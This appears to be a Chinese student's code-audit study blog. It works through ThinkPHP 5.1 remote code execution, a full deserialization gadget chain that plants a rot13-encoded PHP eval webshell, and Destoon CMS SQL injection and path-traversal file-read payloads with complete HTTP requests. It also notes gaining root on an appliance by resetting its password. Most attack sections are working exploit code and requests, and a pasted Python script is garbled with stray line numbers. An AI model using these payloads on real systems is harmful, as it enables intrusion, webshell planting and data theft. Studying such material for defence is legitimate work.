![image-20241007173251086](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007173251086.png?imageMogr2/format/webp)

代码审计得到



![image-20241007173351150](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007173351150.png?imageMogr2/format/webp)







```
绑定参数的时候 $reflect->getParameters() 是两个数组值，这里要传两个数组进去,所以使用call_user_func_array函数，传入调用函数名称，以及参数

所以最终poc
http://vul.ink/tp51/index.php?s=/index/think\App/invokeFunction&function=call_user_func_array&vars[0]=system&vars[1][0]=whoami

说明调用call_user_func_array的时候，vars[0]是第一个参数为函数名称是字符串，&vars[1]是第二个参数，必须要是一个数组，这里是0 => "whoami"的参数数组
```





#### tp反序列化漏洞

创建反序列化入口点

```c++
    public function pop(){
        unserialize(request()->get('dada'));
        return "ok";
    }
```

跟链子之前不得不感慨挖这些链子真费神啊

```php
1.寻找_destruct方法
    //thinkphp/library/think/process/pipes/Windows.php
    public function __destruct()
    {
        $this->close();
        $this->removeFiles();
    }
	跟进removeFiles()
    private function removeFiles()
    {
        foreach ($this->files as $filename) {
            if (file_exists($filename)) {
                @unlink($filename);
            }
        }
        $this->files = [];
    }
	file_exists($filename)，@unlink($filename)均会把$filename当作字符串处理，此时可以寻找__ToString方法
2.寻找__ToString
        //thinkphp/library/think/Model.php
        public function __toString()
    {
        return $this->toJson();
    }
	跟进toJson()
    public function toJson($options = JSON_UNESCAPED_UNICODE)
    {
        return json_encode($this->toArray(), $options);
    }
	跟进json_encode($this->toArray(), $options);
	跟进$this->toArray()
        
        public function toArray()
    {
        $item    = [];
        $visible = [];
        $hidden  = [];

        $data = array_merge($this->data, $this->relation);

        // 过滤属性
        if (!empty($this->visible)) {
            $array = $this->parseAttr($this->visible, $visible);
            $data  = array_intersect_key($data, array_flip($array));
        } elseif (!empty($this->hidden)) {
            $array = $this->parseAttr($this->hidden, $hidden, false);
            $data  = array_diff_key($data, array_flip($array));
        }

        foreach ($data as $key => $val) {
            if ($val instanceof Model || $val instanceof ModelCollection) {
                // 关联模型对象
                $item[$key] = $this->subToArray($val, $visible, $hidden, $key);
            } elseif (is_array($val) && reset($val) instanceof Model) {
                // 关联模型数据集
                $arr = [];
                foreach ($val as $k => $value) {
                    $arr[$k] = $this->subToArray($value, $visible, $hidden, $key);
                }
                $item[$key] = $arr;
            } else {
                // 模型属性
                $item[$key] = $this->getAttr($key);
            }
        }
        // 追加属性（必须定义获取器）
        if (!empty($this->append)) {
            foreach ($this->append as $key => $name) {
                if (is_array($name)) {
                    // 追加关联对象属性
                    $relation   = $this->getAttr($key);
                    $item[$key] = $relation->append($name)->toArray();
                } elseif (strpos($name, '.')) {
                    list($key, $attr) = explode('.', $name);
                    // 追加关联对象属性
                    $relation   = $this->getAttr($key);
                    $item[$key] = $relation->append([$attr])->toArray();
                } else {
                    $relation = Loader::parseName($name, 1, false);
                    if (method_exists($this, $relation)) {
                        $modelRelation = $this->$relation();
                        $value         = $this->getRelationData($modelRelation);

                        if (method_exists($modelRelation, 'getBindAttr')) {
                            $bindAttr = $modelRelation->getBindAttr();
                            if ($bindAttr) {
                                foreach ($bindAttr as $key => $attr) {
                                    $key = is_numeric($key) ? $attr : $key;
                                    if (isset($this->data[$key])) {
                                        throw new Exception('bind attr has exists:' . $key);
                                    } else {
		$item[$key] = $value ? $value->getAttr($attr) : null; //关注这里
                                    }
                                }
                                continue;
                            }
                        }
                        $item[$name] = $value;
                    } else {
                        $item[$name] = $this->getAttr($name);
                    }
                }
            }
        }
        return !empty($item) ? $item : [];
    }
    
	重点关注 $item[$key] = $value ? $value->getAttr($attr) : null; //关注这里$value->getAttr($attr)若$value可控	则可触发别的对象的getAttr或者别的对象的__call

    $value   = $this->getRelationData($modelRelation);
    if (method_exists($modelRelation, 'getBindAttr')) {
        关注$modelRelation，并且注意$modelRelation是一个对象并且需要存在getBindAttr方法才可以走到if语句中
     
    $modelRelation = $this->$relation();
        $modelRelation的值由调用$this->$relation();返回值取得，$relation必须是this下的一个方法，且返回可控
        $relation = Loader::parseName($name, 1, false);
        查看parseName内部代码逻辑知道就是返回正常的$name函数
            if (!empty($this->append)) {
            foreach ($this->append as $key => $name) {
        
        $name来自$this->append可控，
            
现在需要找到this对象下的方法函数可以返回指定的对象
            找到⽤getError方法
            
            public function getError()
    {
        return $this->error;
    }
    寻找含有getBindAttr的对象且$this->getRelationData($modelRelation)的返回值可控，并且getRelationData的定义 protected function getRelationData(Relation $modelRelation) $modelRelation必须是Relation类或者子类
        
        找到这个抽象类
        
        abstract class OneToOne extends Relation
        
        抽象类不可实例化
        找到其子类
        class BelongsTo extends OneToOne
        
        再来看$this->getRelationData($modelRelation)函数
        
        先来构建poc走到这里$this->getRelationData($modelRelation)
        
        public function index()
    {
        $windows = new \think\process\pipes\Windows(true,1);
        $one = new \think\model\relation\BelongsTo(new \app\common\model\Goods(),"\\think\\Model\\Pivot","","");
        $output = new \think\console\Output();
        $model = new \think\model\Pivot();
        $model->setAppend(array("ink"=>"getError"));
        $model->setParent($output);
        $model->setError($one);
        $windows->setFiles(array($model));
        echo urlencode(serialize($windows));
    }
                
                走到
                    $this->getRelationData($modelRelation)
                    
                    if ($this->parent && !$modelRelation->isSelfRelation() && get_class($modelRelation->getModel()) == get_class($this->parent)) {
            $value = $this->parent;
        } 
                进到这个if分支
         $modelRelation->isSelfRelation()
                    
                      public function isSelfRelation()
    {
        return $this->selfRelation;
    }
                
              $this->selfRelation为0
                  
                  get_class($modelRelation->getModel()) == get_class($this->parent)


		继续构造poc。。。
                  
     public function index()
    {
        $windows = new \think\process\pipes\Windows(true,1);
        $query = new \think\db\Query();
        $query->setModel(new \think\console\Output());
        $one = new \think\model\relation\BelongsTo(new \app\common\model\Goods(),"\\think\\Model\\Pivot","","");
        $one->setSelfRelation(0);
        $one->setQuery($query);
        $output = new \think\console\Output();
        $model = new \think\model\Pivot();
        $model->setAppend(array("ink"=>"getError"));
        $model->setParent($output);
        $model->setError($one);
        $windows->setFiles(array($model));
        echo urlencode(serialize($windows));
    }
        md有个傻逼更新完poc没生成输入到反序列化中就一直跑断点，我一直奇怪这个属性值为啥没更改。。。
            构造poc
          public function index()
    {
        $windows = new \think\process\pipes\Windows(true,1);
        $output = new \think\console\Output();
        $output->setStyles(array("getAttr"));
        $query = new \think\db\Query();
        $query->setModel($output);
        $one = new \think\model\relation\BelongsTo(new \app\common\model\Goods(),"\\think\\Model\\Pivot","","");
        $one->setSelfRelation(0);
        $one->setQuery($query);
        $one->setBindAttr(array("asdax"=>"21312"));
        $output = new \think\console\Output();
        $model = new \think\model\Pivot();
        $model->setAppend(array("ink"=>"getError"));
        $model->setParent($output);
        $model->setError($one);
        $windows->setFiles(array($model));
        echo urlencode(serialize($windows));
    }
                
	进到这里
        
```

![image-20241007223009951](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007223009951.png?imageMogr2/format/webp)



不知道为啥$this->styles属性set没改成功，这里直接改类的定义了

进入

```php
protected function block($style, $message)
    {
        $this->writeln("<{$style}>{$message}</$style>");
    }
其中$message我们可控
    跟进
    
public function writeln($messages, $type = self::OUTPUT_NORMAL)
    {
        $this->write($messages, true, $type);
    }

跟
    public function write($messages, $newline = false, $type = self::OUTPUT_NORMAL)
    {
        $this->handle->write($messages, $newline, $type);
    }

	$this->handle可控，看调用任意函数的write方法
  
        
        
        // thinkphp/library/think/session/driver/Memcache.php
 
public function write($sessID, $sessData)
{
return $this->handler->set($this->config['session_name'] .
$sessID, $sessData, 0, $this->config['expire']);
}

跟set
    
    // thinkphp/library/think/cache/driver/File.php
 public function set($name, $value, $expire = null)
 {

    有些地方不知道为啥我设置属性的值无法正常更改，只能修改在代码的construct里面了
 
        明天跟下为啥值序列化的时候修改了，反序列化的时候又没了吧。

```

哎，看了下代码发现是我太傻逼了

![image-20241008105431165](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008105431165.png?imageMogr2/format/webp)

output在设置属性之后又被我创建了一次，等于之前对象的属性又变成初始的了。。。犯了好多不细心的错误



现在的poc就能进入到



```c++
public function index()
    {
        $windows = new \think\process\pipes\Windows(true,1);
        $file = new \think\cache\driver\File();
        $mem = new \think\session\driver\Memcache();
        $mem->setHandler($file);
        $output = new \think\console\Output();
        $output->setStyles(array("getAttr"));
        $output->setHandle($mem);
        $query = new \think\db\Query();
        $query->setModel($output);
        $one = new \think\model\relation\BelongsTo(new \app\common\model\Goods(),"\\think\\Model\\Pivot","","");
        $one->setSelfRelation(0);
        $one->setQuery($query);
        $one->setBindAttr(array("asdax"=>"21312"));
        $model = new \think\model\Pivot();
        $model->setAppend(array("ink"=>"getError"));
        $model->setParent($output);
        $model->setError($one);
        $windows->setFiles(array($model));
        echo urlencode(serialize($windows));
    }
```



现在poc就能进入到file.php内部了



![image-20241008105959954](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008105959954.png?imageMogr2/format/webp)



```c++
set方法的$name可控
    
```

![image-20241008113052575](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008113052575.png?imageMogr2/format/webp)



filename拼接了类属性，文件名部分可控，



![image-20241008113127522](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008113127522.png?imageMogr2/format/webp)



```
setTagItem函数调用set函数又将文件名作为内容写入，第二次调用set函数又会拼接过滤器，导致没有加密的exit函数被异常转换导致代码执行
```

抽象类点一下这个找子类

![image-20241007210812023](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007210812023.png?imageMogr2/format/webp)



最终poc

```c++
public function index()
    {
        $windows = new \think\process\pipes\Windows(true,1);
        $file = new \think\cache\driver\File();
        $file->setTag(true);
        $file->setOptions([
            'expire'        => 0,
            'cache_subdir'  => true,
            'prefix'        => '',
            'path'          => 'php://filter/write=string.rot13/resource=<?
cuc @riny($_TRG[_]);?>',
            'data_compress' => false,
        ]);
        $mem = new \think\session\driver\Memcache();
        $mem->setHandler($file);
        $output = new \think\console\Output();
        $output->setStyles(array("getAttr"));
        $output->setHandle($mem);
        $query = new \think\db\Query();
        $query->setModel($output);
        $one = new \think\model\relation\BelongsTo(new \app\common\model\Goods(),"\\think\\Model\\Pivot","","");
        $one->setSelfRelation(0);
        $one->setQuery($query);
        $one->setBindAttr(array("asdax"=>"21312"));
        $model = new \think\model\Pivot();
        $model->setAppend(array("ink"=>"getError"));
        $model->setParent($output);
        $model->setError($one);
        $windows->setFiles(array($model));
        echo urlencode(serialize($windows));
    }

```

```c++
注意由于文件名含?所以这个反序列化链只能在linux触发
```





### 快速代码审计学习

from dada师傅



wa

### destoon

```c++
自己上手的第一款php吧
```



![image-20241008222014464](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008222014464.png?imageMogr2/format/webp)



```c++
随便点点网站发现是没用mvc接口路由的，直接来看后台鉴权
```

定位

admin.php

![image-20241008222437599](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008222437599.png?imageMogr2/format/webp)

```c++
这里出现第一个问题，实战上后台文件名管理员是基本上会修改的，我们除了看越权再看看能不能拿到后台路径
```





![image-20241008223314547](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008223314547.png?imageMogr2/format/webp)



common.inc.php配置了对get以及post数据进行转义



![image-20241008223558049](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008223558049.png?imageMogr2/format/webp)



查看文件其实这里还是有mvc的，需要到common.inc.php定义了in_destoon才可以访问

![image-20241008223902041](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008223902041.png?imageMogr2/format/webp)

之后的变量似乎都能变量覆盖，但是好像没什么用，因为这里写入的变量后门出现的变量都一定会初始值吧

![image-20241008224549821](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008224549821.png?imageMogr2/format/webp)

发现还是能去覆盖的，主要就是去找这种没用set的值，一般都会用isset去判断



以为这里就要收获任意文件包含一枚了，但是很可惜intval处理过了，不然就能利用了





![image-20241008224252066](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008224252066.png?imageMogr2/format/webp)



看数据库连接文件似乎不存在set binary之类的话语，后续考虑宽字节注入



```
$destoon_auth = get_cookie('auth');
if($destoon_auth) {	
	$_dauth = explode("\t", decrypt($destoon_auth, md5(DT_KEY.$_SERVER['HTTP_USER_AGENT'])));
	$_userid = isset($_dauth[0]) ? intval($_dauth[0]) : 0;
	$_username = isset($_dauth[1]) ? trim($_dauth[1]) : '';
	$_groupid = isset($_dauth[2]) ? intval($_dauth[2]) : 3;
```



定位到鉴权函数代码

get_cookie

```c++
从cookie中取出auth，这里cookie的前缀前台是能获取的，重点就是这个解密函数了md5(DT_KEY.$_SERVER['HTTP_USER_AGENT'])
    可以知道这个系统的安全性就依赖于DT_KEY
    define('DT_KEY', $CFG['authkey']);
	DT_KEY来自于$CFG['authkey']，$CFG['authkey']来自于系统配置文件暂时无法获取，但是我们拿下了DT_KEY就可以接管认证权限了
```

瞅瞅看看这个authkey的生成机制是怎么用的



![image-20241008230911808](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241008230911808.png?imageMogr2/format/webp)



随机生成的不用看了

整个后端鉴权逻辑没用问题，并且后台文件可以被重命名掉，所以忽略后端

```c++
接下来重点看是否宽字节注入，关注isset，关注authkey的获取
```



![image-20241009102151533](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009102151533.png?imageMogr2/format/webp)

![image-20241009102348236](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009102348236.png?imageMogr2/format/webp)



考虑前端模块是否能直接包含后端模块，所有鉴权只在文件入口做了，只要前端文件能包含后端文件就能访问后端，也就是只要有一个文件包含漏洞就能rce



由于大多数网站不开启会员注册功能，所以这里直接来看前台权限

#### 1.前台有条件的host参数导致的sql注入

![image-20241009105935368](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009105935368.png?imageMogr2/format/webp)



代码11行从请求header头取出host参数



![image-20241009110129919](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009110129919.png?imageMogr2/format/webp)



这个参数是可以通过header头修改host参数修改的，但是注意这里必须以ip访问的形式可以正常访问destoon系统才可以这么做。

```c++
注意这里似乎仅仅支持nginx服务器，阿帕奇不行的
```

并且前面分析我们指定，common.inc.php仅仅只对get和post数组做了转义，这里没用任何转义

```c++
$host = "'||sleep(2)||'",我本地环境有点问题，这里直接复制，实际host是可以为这个值的
    
    $host = "'||1||'"
    
    哎，服了，挖这个的时候点名被记了，算法课讲依托让我上牛魔,真不如我下来上网课边听边写，上课纯纯浪费生命吧，什么绩不绩点吧，自己玩去吧，不说了，继续看。
    
    这个数据查询我好像没跟到原生语句，但是这里我测试是可以注入的qvq
    
    
```



![image-20241009112039132](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009112039132.png?imageMogr2/format/webp)



我看了9.0的代码也有这个语句，到时候测测这里有没有问题吧





![image-20241009110731588](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009110731588.png?imageMogr2/format/webp)



最终走到原生的sql语句导致注入

注入注意找到时候会进行gb2312转码的就不用看了，不会注入的

--------------------------



![image-20241009222129852](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241009222129852.png?imageMogr2/format/webp)

有一处以为可以利用parse_str特性url编码变量进行变量覆盖漏洞了，可惜这里提取把%替换为##,但是也不失学习了一种防御修复手段呢qvq

后续补充一个点



common.inc.php中会拦截路由中的

```c++
, < " '
```

![image-20241010111051571](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010111051571.png?imageMogr2/format/webp)



但是这里仅仅只是会取到get方式，并且程序中其实$_GET和post传参都是可以正常使用，所以后续考虑注入全部用post传参。

![image-20241010111215219](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010111215219.png?imageMogr2/format/webp)



​	![image-20241010111202005](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010111202005.png?imageMogr2/format/webp)



#### 宽字节注入回顾

针对addslash

```c++
1.可以找有stripslash删掉单引号的函数处理
2.利用字节编码再多出来一个\转义\
3.利用字节编码吃掉\
4.利用字节编码多出来一个'
```



```c++
1.数据库使用gbk编码，无iconv转换，没用使用character_set_client=binary 一字节一字节读取
    直接使用%df
2.数据库使用编码忽略，使用character_set_client=binary但有iconv转换，
    $id = iconv('utf-8', 'gbk', $id);
	使用錦 ' 拿出来一个\转义原有的\
	$id = iconv('utf-8', 'gb2312', $id);
 	不行的，拿不来27或者5c

```

```c++
https://www.toolhelper.cn/Encoding/GBK
gbk
0x00 到 0x7F
第一个字节范围是 0x81 到 0xFE，可用作汉字的第一个字节。
第二个字节范围是 0x40 到 0xFE（去掉了 0x7F）来表示汉字的第二个字节。

https://www.toolhelper.cn/Encoding/GB2312
gb2312
0x00 到 0x7F
第一个字节：范围是 0xA1 到 0xFE。
第二个字节：范围是 0xA1 到 0xFE（去掉了 0x7F）。
```

```c++
这里字符转化用的gb2312，数据库使用的gbk，这里gb2312在gbk范围之类，数据库也没有开启binary二进制流，所以这里凡是有iconv做转化的都没有
    
    说下转化机制
    
```

![image-20241010153331973](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010153331973.png?imageMogr2/format/webp)



复制下来的就是utf-8编码的，可以转为

![image-20241010153420557](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010153420557.png?imageMogr2/format/webp)



可以在url中输入%E6%AC%B9



iconv(utf-8,gbk,$str).

根据%E6%AC%B9找到utf-8对应字符，在gbk找到相应字符，转化为gbk编码



```c++
此时%df是不行的，因为先会去utf-8找对应字符，而压根就没这个字符，连字符转化也没有,考虑汉字字符拿到5c，27等逃逸也是不行的，因为最后出来的gb2312编码出去ascil码之外都是2位的，gbk也是两位去读取。
```

```c++
后面注入不看这个涉及iconv转化的了
```



#### 记录一些可能产生漏洞点

```c++
tohtml(
    common.inc.php
    define('IN_DESTOON', true);
    DT_KEY
    $swf_auth = md5(
        urldecode
```



#### 条件竞争任意文件读取（失败）

```c++
我爱代码审计铁铁！！！！
    定位/upload.php下面的remote函数
    
```

```php
if($remote && strlen($remote) > 17 && strpos($remote, '://') !== false) {
	require DT_ROOT.'/include/remote.class.php';
	$do = new remote($remote, $uploaddir);
}
检查remote长度以及是否含有协议头://，新建一个remote对象，直接到漏洞产生文件文件吧


```

```php
if(@copy($this->file, DT_ROOT.'/'.$this->saveto)) {
			if(DT_CHMOD) @chmod(DT_ROOT.'/'.$this->saveto, DT_CHMOD);
			if(!@getimagesize(DT_ROOT.'/'.$this->saveto)) {
				file_del(DT_ROOT.'/'.$this->saveto);
				return $this->_($L['upload_bad']);
			}
```

```c++
检查是否为图像，不为图像就删除掉，此时这里妥妥是一个盲ssrf，使用条件竞争漏洞可以达到全回显ssrf，但就要止步于此吗？
    
```

```c++
strpos($remote, '://') !== false
    检查是否用协议，copy函数是支持本地文件读取的，那么能否可以读取本地文件
    
```

fuzz一下



```php
<?php

if(@copy($_GET['file'],'1.jpg'))
{
	echo 'success';
}
else
{
	echo 'fail';
}
```

```c++
经过我的测试，$_GET['file']如下要求
    必须以\作为目录分割，
    支持路径穿越！！！
    开头符号不能是\或者/
    file参数需要包含://
最终在我的测试之下发现了poc
    a\..\\://\..\config.inc.php

```

![image-20241010231439250](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010231439250.png?imageMogr2/format/webp)



虽然程序会对\转义，但这并不影响最终结果



![image-20241010231527496](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241010231527496-redacted.png?imageMogr2/format/webp)



成功读取！！！，但别高兴，我们还有获取到路径名

```c++
路径是固定的，主要就是filename，查看filename的生成逻辑
```

```c++
if($savename) {
            $this->savename = $this->adduserid ? str_replace('.'.$this->ext, $this->userid.'.'.$this->ext, $savename) : $savename;
        } else {
			$this->uptime = $DT_TIME;
            $name = date('H-i-s', $this->uptime).'-'.rand(10, 99);
            $this->savename = $this->adduserid ? $name.'-'.$this->userid.'.'.$this->ext : $name.'.'.$this->ext;
        }

获取当前系统时间转化为小时分钟秒-rand(10,99)-1.png
    还是可以race的！！！z
	后面着重看看poc的编写吧
    哎，大学事情太多了隔了一天才有时间过来继续研究了。
```

我第二次回顾了一下这段代码

```c++
if($swf_userid != $_userid && is_md5($swf_auth)) {
		$swf_groupid = intval($swf_groupid);
		if($swf_auth = md5($swf_userid.$swf_username.$swf_groupid.DT_KEY.$DT_IP)) {
			$_userid = $swf_userid;
			$_username = $swf_username;
			$_groupid = $swf_groupid;
			$MG = cache_read('group-'.$_groupid.'.php');
```

if($swf_auth = md5($swf_userid.$swf_username.$swf_groupid.DT_KEY.$DT_IP)) {

发现什么有



if($swf_auth = md5($swf_userid.$swf_username.$swf_groupid.DT_KEY.$DT_IP))

我们能进去实际上是这里少了一个= 所以这里其实if变成了赋值语句才能进去

```c++
服了，不行这里放弃了，除了并发创建并发请求的思路我也尝试大量并发创建出现重命名文件1.png（1）的情况，但是1.png（1）还是会被清除，这个实际利用太苛刻了，放弃这里了
```

```c++
GIF898a 绕getimagesize
```

```c++
白高兴了，哎服了。大起大落。
```





![image-20241012201219190](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241012201219190.png?imageMogr2/format/webp)



```c++
不得不说这套cms的代码安全层面考虑的很好，在1几年正对sort的注入都已经使用了键值方法去处理查询
```



#### 略微鸡肋的sql注入

```c++
search.php拼接进数据库，观察$keyword流转
```

![image-20241012210548236](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241012210548236.png?imageMogr2/format/webp)



common.inc.php

```php
$kw = isset($kw) ? htmlspecialchars(str_replace(array("\'"), array(''), trim(urldecode($kw)))) : '';
```



```php
$keyword = $kw ? str_replace(array(' ', '*'), array('%', '%'), $kw) : '';
```



$keyword来自于$kw去除了空格符号和*为%



```c++
$kw有去除\'的操作，这时候能看到位点在哪里吗
```

```c++
urldecode($kw)，进行url编码，两次编码就可以绕转义
   
    
```



poc

```c++
'||sleep(1)||' doubleurlencode-->  %25%32%35%25%32%37%25%37%63%25%37%63%25%36%35%25%37%38%25%37%30%25%32%38%25%33%31%25%32%39%25%37%63%25%37%63%25%32%37%25%32%35
```

最终poc

```c++
POST /destoon_lvse/sell/search.php?list=0&fields=0&fromdate=&todate=&catid=0&areaid=0&minprice=&maxprice=&order=2&x=64&y=14 HTTP/1.1
Host: vul.ink
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Referer: http://vul.ink/destoon_lvse/sell/search.php
Connection: close
Cookie: c9v_username=destoon;
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 129

kw=%25%32%35%25%32%37%25%37%63%25%37%63%25%36%35%25%37%38%25%37%30%25%32%38%25%33%31%25%32%39%25%37%63%25%37%63%25%32%37%25%32%35
```

跟进最终的sql语句



![image-20241012211335602](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241012211335602.png?imageMogr2/format/webp)



但是这里并不会延迟，这是为什么呢



![image-20241012212419504](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241012212419504.png?imageMogr2/format/webp)

这里其实sleep（1）不会执行可以考虑构造子查询注入



```c++
(select 1 from (select sleep(1))x)
```

```c++
(select 1 from (select sleep(5))x)
```

![image-20241012212709831](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241012212709831.png?imageMogr2/format/webp)

这样就可以注入了，但是搜索字符有30的限制，所以不考虑这个了,但是我实战搜索了下，实际上还是有站点会把提示词搞多点的



前面傻逼了。。。

```c++
%'||sleep(1)#
```

```c++
SELECT COUNT(*) as amount FROM destoon_sell WHERE status=3 AND catid=2 AND keyword LIKE '%%'||sleep(1)#%'
```

之间这样用注入

```c++
%'||if(1,sleep(1),1)#
```



php这边审计还是得多多看看源代码，学习一些漏洞，这里先继续跟进dada师傅的代码审计学习python，java，go的站点审计，顺带了解基础的框架路由知识，尤其是go这块我想好好学习下，到时候写个sso，saas类似的安全认证系统后端出来当作自己的项目经历把（学go是卑微想进byte）

另外一方面还是得拉高学习效率，本身学习时间就不多了，要学习的东西好多好多，好好加油吧k哥





### 某流量设备未授权rce



1.源码获取

```c++
这个设备，可以通过单⽤户或者救援模式的⽅式先进⼊ssh，这个没有什么困难的。所谓单⽤
户的⽅式指的就是常⻅的linux忘记密码⽤的那个。
https://blog.csdn.net/u013185349/article/details/127301113
https://blog.csdn.net/qq_41765918/article/details/124102233
也可以采⽤usb启动的⽅式，进⼊救援模式。进⼊之后，将硬盘挂载上，然后直接修改root密
码即可。
    
就是本地拿到linux设备了进行linux密码重置
```

2.查看系统架构

```c++
centos7以上默认才是systemd
    service --status-all 查看启动服务
    cat /etc/rc.local 查看开机启动项
    supervisord status 查看托管启动项
    cat /etc/supervisord.conf
;[include]
;files = relative/directory/*.ini
[include]
files = /opt/work/supervisor/S*

去看具体的服务配置

查看端口监听服务

netstat -nlp
ss -lp


find / -name nginx.conf
查看nginx配置文件
location ~ /dadacms/home/ {
61 proxy_pass https://$server_addr/dadacms/admin/;
62 if ($server_addr ~ :) {
63 proxy_pass 
https://[$server_addr]/dadacms/admin/;
64 }
这里proxy_pass就是反代

location ~
/dadacms/state|/dadacms/alarm|/dadacms/threat|/dadacms/weakpasswd|/dada
cms/analy|/dadacms/diagnoses|/dadacms/rules|/dadacms/admin|/dadacms/con
fig|/dadacms/security|/dadacms/strategy/|/dadacms/report/|/dadacms/scre
en/|/dadacms/bigscreen|/dadacms/dashboard|/dadacms/linkage_disposal/|/d
adacms/north/ {
2 include fastcgi_params;
3 fastcgi_split_path_info ^(/)(.*)$;
4 fastcgi_pass unix:/opt/work/web/sensor/www/fastcgi.sock;
5 fastcgi_buffer_size 65536k;
6 fastcgi_buffers 8 65536k

这里fastcgi_pass unix:/opt/work/web/sensor/www/fastcgi.sock;也是反代

反代到unix:/opt/work/web/sensor/www/fastcgi.sock这个linux套接字中，也是一种协议

```

![image-20241020144949318](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241020144949318.png?imageMogr2/format/webp)



![image-20241020144955481](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241020144955481.png?imageMogr2/format/webp)



vim /proc/3177/cmdline

ps -aux|grep 3177



![image-20241020145038012](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241020145038012.png?imageMogr2/format/webp)



```c++
from flask import Flask, request, jsonify, abort

app = Flask(__name__)

# 假设我们有一个简单的用户数据库
users = {
    "user1": "password1",
    "user2": "password2"
}

# 鉴权装饰器
def require_auth(f):
    def decorated(*args, **kwargs):
        auth = request.authorization  # 获取请求中的身份验证信息
        if not auth or not (auth.username in users and users[auth.username] == auth.password):
            abort(401)  # 未授权
        return f(*args, **kwargs)
    decorated.__name__ = f.__name__  # 保留原函数名
    return decorated

# 受保护的路由
@app.route('/protected')
@require_auth
def protected_route():
    return jsonify({"message": "This is a protected route!"})

# 测试路由
@app.route('/')
def home():
    return jsonify({"message": "Welcome to the home page!"})

if __name__ == '__main__':
    app.run(debug=True)
        

这里的修饰器就是@require_auth

```

#### wait for code

```c++
# encoding=utf8
import json
import os
import sys
dirs = []
files = []
def traversal_files(path):
 for item in os.scandir(path):
 if item.is_dir():
 dirs.append(item.path)
 traversal_files(item.path)
 elif item.is_file():
 files.append(item.path)
def get_unauth(file, contentLines):
 unauthFuncs = []
 unauthCheck = False
22 checkIndex = 0
23 route = ''
24 for index, line in enumerate(contentLines):
25 line = line.strip()
26 if '.route(' in line:
27 route = line
28 unauthCheck = True
29 # 在route修饰器下10⾏代码中寻找函数
30 checkIndex = index + 10
31 continue
32 if unauthCheck is True and index <= checkIndex:
33 # 存在login_required说明需要授权,退出校验
34 if 'login_required' in line or 'admin_required' in line:
35
36 # 检测是否被注释掉,如果#在required之前说明被注释掉了
37 pos1 = line.find('required')
38 pos2 = line.find('#')
39 # 说明不存在注释，所以不是未授权接⼝
40 if pos2 == -1:
41 unauthCheck = False
42 continue
43 else:
44 # 先login_required再注释，说明该语句其实没有被注释
45 if pos1 <= pos2:
46 unauthCheck = False
47 continue
48 # 找到函数名
49 funcPrefix = 'def '
50 if line.startswith(funcPrefix):
51 funcName = str(line.split(' ')[1]).split('(')[0]
52 unauthCheck = False
53 checkIndex = 0
54 unauthFuncs.append({
55 'file': file,
56 'line': index,
57 'func': funcName,
fcmit.cc
58 'route': route
59 })
60 return unauthFuncs
61
62
63 def main(args):
64 version = args[1]
65 path = args[2]
66 traversal_files(path)
67 unauthFuncs = []
68 for file in files:
69 if not file.endswith('.py'):
70 continue
71 with open(file, 'r') as f:
72 content = f.readlines()
73 ret = get_unauth(file, content)
74 unauthFuncs.extend(ret)
75 output = '%s.txt' % version
76 with open(output, 'w') as f:
77 f.write(json.dumps(unauthFuncs, indent=4, separators=(", ", " =
")))
78
79 if __name__ == '__main__':
80 main(sys.argv)
81
```

这里是dada师傅写的一个寻找没用被鉴权修饰器修饰的代码，等后面我也写一个修修吧



